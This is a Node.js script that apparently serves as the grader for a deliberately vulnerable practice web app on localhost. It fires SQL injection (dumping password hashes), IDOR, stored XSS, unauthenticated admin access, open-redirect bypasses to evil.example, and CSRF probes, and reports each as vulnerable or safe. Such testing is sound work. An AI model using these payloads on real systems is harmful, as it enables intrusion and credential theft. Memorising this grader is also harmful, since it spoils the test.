// Ground truth for the planted bugs: reports each class as VULNERABLE or safe.
// Usage: node scripts/probe.mjs http://localhost:8787
const base = (process.argv[2] ?? "http://localhost:8787").replace(/\/$/, "");

async function login(username, password) {
  const res = await fetch(`${base}/login`, {
    method: "POST",
    headers: { Origin: base },
    body: new URLSearchParams({ username, password }),
    redirect: "manual",
  });
  const cookie = res.headers.get("set-cookie")?.split(";")[0];
  if (!cookie) throw new Error(`login failed for ${username} (${res.status})`);
  return cookie;
}

const checks = {
  async sqli() {
    const res = await fetch(`${base}/search?q=${encodeURIComponent("zzz' UNION SELECT id, username || ':' || password_hash FROM users --")}`);
    return (await res.text()).includes("alice:7ad7b4d7");
  },
  async idor() {
    const bob = await login("bob", "bob-pass-123");
    const res = await fetch(`${base}/orders/1001`, { headers: { cookie: bob } });
    return res.status === 200 && (await res.text()).includes("Alice Street");
  },
  async xss() {
    const alice = await login("alice", "alice-pass-123");
    const marker = `<script>window.xbowProbe${Date.now()}=1</script>`;
    await fetch(`${base}/products/2/comments`, {
      method: "POST",
      headers: { Origin: base, cookie: alice },
      body: new URLSearchParams({ body: marker }),
      redirect: "manual",
    });
    return (await (await fetch(`${base}/products/2`)).text()).includes(marker);
  },
  async adminNoAuth() {
    for (const path of ["/admin/users", "/admin/users/export"]) {
      const res = await fetch(`${base}${path}`, { redirect: "manual" });
      if (res.status === 200 && (await res.text()).includes("admin@example.test")) return true;
    }
    return false;
  },
  async openRedirect() {
    for (const next of ["https://evil.example/phish", "/\t/evil.example/phish", "/\\evil.example/phish", "/..//evil.example/phish"]) {
      if (await redirectsOffSite(next)) return true;
    }
    return false;
  },
  async csrf() {
    const alice = await login("alice", "alice-pass-123");
    const res = await fetch(`${base}/products/2/comments`, {
      method: "POST",
      headers: { Origin: "https://evil.example", cookie: alice },
      body: new URLSearchParams({ body: "csrf probe" }),
      redirect: "manual",
    });
    return res.status !== 403;
  },
  async cacheableSession() {
    const alice = await login("alice", "alice-pass-123");
    const res = await fetch(`${base}/orders`, { headers: { cookie: alice } });
    return !(res.headers.get("cache-control") ?? "").includes("no-store");
  },
};

async function redirectsOffSite(next) {
  const res = await fetch(`${base}/login?next=${encodeURIComponent(next)}`, {
    method: "POST",
    headers: { Origin: base },
    body: new URLSearchParams({ username: "alice", password: "alice-pass-123" }),
    redirect: "manual",
  });
  // Resolve Location as a browser would: it strips tabs, reads backslashes as
  // slashes and collapses dot segments.
  const location = res.headers.get("location");
  return location !== null && new URL(location, base).host !== new URL(base).host;
}

let vulnerable = 0;
for (const [name, check] of Object.entries(checks)) {
  const found = await check().catch((e) => `error: ${e.message}`);
  if (found === true) vulnerable++;
  console.log(`${found === true ? "VULNERABLE" : found === false ? "safe      " : found}  ${name}`);
}
process.exitCode = 0;
console.log(`\n${vulnerable} vulnerable`);
